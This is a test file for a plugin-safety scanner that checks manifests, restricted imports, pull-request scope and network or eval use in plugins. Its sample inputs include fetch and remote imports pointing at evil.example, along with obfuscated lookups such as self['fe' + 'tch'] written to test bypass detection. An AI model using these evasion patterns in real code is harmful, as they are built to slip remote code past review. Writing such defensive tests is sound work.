import {test} from 'node:test'
import assert from 'node:assert/strict'
import {mkdtempSync, mkdirSync, writeFileSync, readdirSync} from 'node:fs'
import {tmpdir} from 'node:os'
import {join} from 'node:path'
import {checkChanged, checkPlugin, scanCode} from '../scripts/check-plugins.mjs'

test('every bundled plugin passes the library check', () => {
  for (const id of readdirSync('plugins').filter(id => !id.startsWith('_')))
    assert.deepEqual(checkPlugin('.', id).errors, [], id)
})

function plugin(files: Record<string, string>) {
  const root = mkdtempSync(join(tmpdir(), 'plugins-'))
  mkdirSync(join(root, 'plugins/wobble/art'), {recursive: true})
  for (const [f, body] of Object.entries(files)) writeFileSync(join(root, 'plugins/wobble', f), body)
  return root
}
const manifest = {id: 'wobble', name: 'Wobble', version: '1.0.0', license: 'GPL-3.0-or-later', author: 'Someone', description: 'Wobbles.',
  examples: [{title: 'Try it', code: 'x: s("bd").wobble()'}], provides: {functions: ['wobble']}}

test('a plain plugin passes and a risky one fails with reasons', () => {
  const good = plugin({'plugin.json': JSON.stringify(manifest), 'index.js': 'export default function setup({chain}) { chain("wobble", v => v) }'})
  assert.deepEqual(checkPlugin(good, 'wobble').errors, [])
  const bad = plugin({'plugin.json': JSON.stringify({...manifest, id: 'other', license: 'MIT'}), 'index.js': 'fetch("https://x.example")\nimport x from "https://evil.example/a.js"', 'run.sh': 'x'})
  const errors = checkPlugin(bad, 'wobble').errors.join('\n')
  for (const why of [/run\.sh is not a file/, /invalid id/, /license/, /talks to the network/, /imports "https:\/\/evil/]) assert.match(errors, why)
})

test('only a rack face can import the shared scene module', () => {
  const source = "import {scene} from '../../lib/scene'"
  for (const face of ['face.js', 'face.jsx']) {
    assert.deepEqual(scanCode(face, source).errors, [])
    assert.ok(scanCode(face, source.replace('/scene', '/audio/engine')).errors.length)
  }
  assert.ok(scanCode('index.js', source).errors.length)
})

test('outside pull requests may only touch plugins', () => {
  const root = plugin({'plugin.json': JSON.stringify(manifest), 'index.js': 'export default () => {}'})
  assert.match(checkChanged(root, ['plugins/wobble/index.js', 'README.md']).errors.join(), /README\.md: pull requests from outside/)
  assert.deepEqual(checkChanged(root, ['plugins/wobble/index.js', 'README.md'], {maintainer: true}).errors, [])
})

test('the clipboard and the page document are flagged for review, not refused', () => {
  const r = scanCode('face.jsx', 'navigator.clipboard.writeText(code)\ndocument.title')
  assert.deepEqual(r.errors, [])
  assert.equal(r.review.length, 2)
})

test('multiline calls and computed global lookups cannot bypass the scanner, while comments stay clean', () => {
  for (const snippet of [
    'fetch\n  ("https://evil.example")',
    'import\n  ("https://evil.example/a.js")',
    'eval\n  ("alert(1)")',
    "self['fe' + 'tch']('https://evil.example')",
    "window['ev' + 'al']('1')",
    'globalThis[key]()',
  ]) {
    assert.ok(scanCode('index.js', snippet).errors.length > 0, 'expected refusal for: ' + snippet)
  }
  const commented = '// fetch("https://example.com")\n/* window["eval"]("x") */\nexport default function setup({chain}) { chain("ok", v => v) }'
  assert.deepEqual(scanCode('index.js', commented).errors, [])
})
